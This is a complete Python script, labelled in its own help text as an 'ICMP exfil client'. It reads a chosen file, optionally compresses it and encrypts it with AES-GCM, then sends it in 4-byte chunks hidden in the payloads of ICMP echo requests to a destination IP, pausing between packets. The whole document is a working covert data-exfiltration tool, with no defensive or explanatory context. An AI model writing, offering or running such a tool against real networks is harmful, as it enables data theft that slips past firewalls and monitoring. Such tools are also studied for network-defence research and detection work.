#!/usr/bin/env python3
import socket
import struct
import argparse
import time
import zlib
import secrets
import base64
import hashlib
from pathlib import Path
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

def derive_key(key_str: str) -> bytes:
    try:
        raw = bytes.fromhex(key_str)
        if len(raw) == 32:
            return raw
    except Exception:
        pass
    return hashlib.sha256(key_str.encode()).digest()


def send_icmp(dest, payload, ident, seq):
    # ICMP echo request (type=8, code=0)
    header = struct.pack('!BBHHH', 8, 0, 0, ident, seq)
    packet = header + payload
    # compute checksum
    chksum = checksum(packet)
    header = struct.pack('!BBHHH', 8, 0, chksum, ident, seq)
    packet = header + payload
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    sock.sendto(packet, (dest, 0))
    sock.close()


def checksum(data: bytes) -> int:
    if len(data) & 1:
        data += b'\x00'
    s = sum(struct.unpack('!%dH' % (len(data)//2), data))
    s = (s >> 16) + (s & 0xffff)
    s += s >> 16
    return ~s & 0xffff


def main():
    p = argparse.ArgumentParser(description="ICMP exfil client")
    p.add_argument('-d','--dest',   required=True, help='target IP')
    p.add_argument('-f','--file',   required=True)
    p.add_argument('--compress', action='store_true')
    p.add_argument('--encrypt',  action='store_true')
    p.add_argument('--key',      help='AES-GCM key hex or passphrase')
    p.add_argument('-D','--delay',   type=float, default=0.05)
    args = p.parse_args()

    data = Path(args.file).read_bytes()
    if args.compress:
        data = zlib.compress(data)
    if args.encrypt:
        if not args.key:
            p.error('--encrypt requires --key')
        key = derive_key(args.key)
        aes = AESGCM(key)
        nonce = secrets.token_bytes(12)
        data = nonce + aes.encrypt(nonce, data, None)

    length = len(data)
    chunks = [data[i:i+4] for i in range(0, length, 4)]
    # header
    ident = secrets.randbelow(0xffff)
    payload = struct.pack('!I', length)
    send_icmp(args.dest, payload, ident, 0)
    time.sleep(args.delay)
    # data chunks
    for i, c in enumerate(chunks, start=1):
        send_icmp(args.dest, c.ljust(4, b'\x00'), ident, i)
        time.sleep(args.delay)
    print(f"[+] Sent {args.file} ({length} bytes) in {len(chunks)} chunks")

if __name__ == '__main__':
    main()
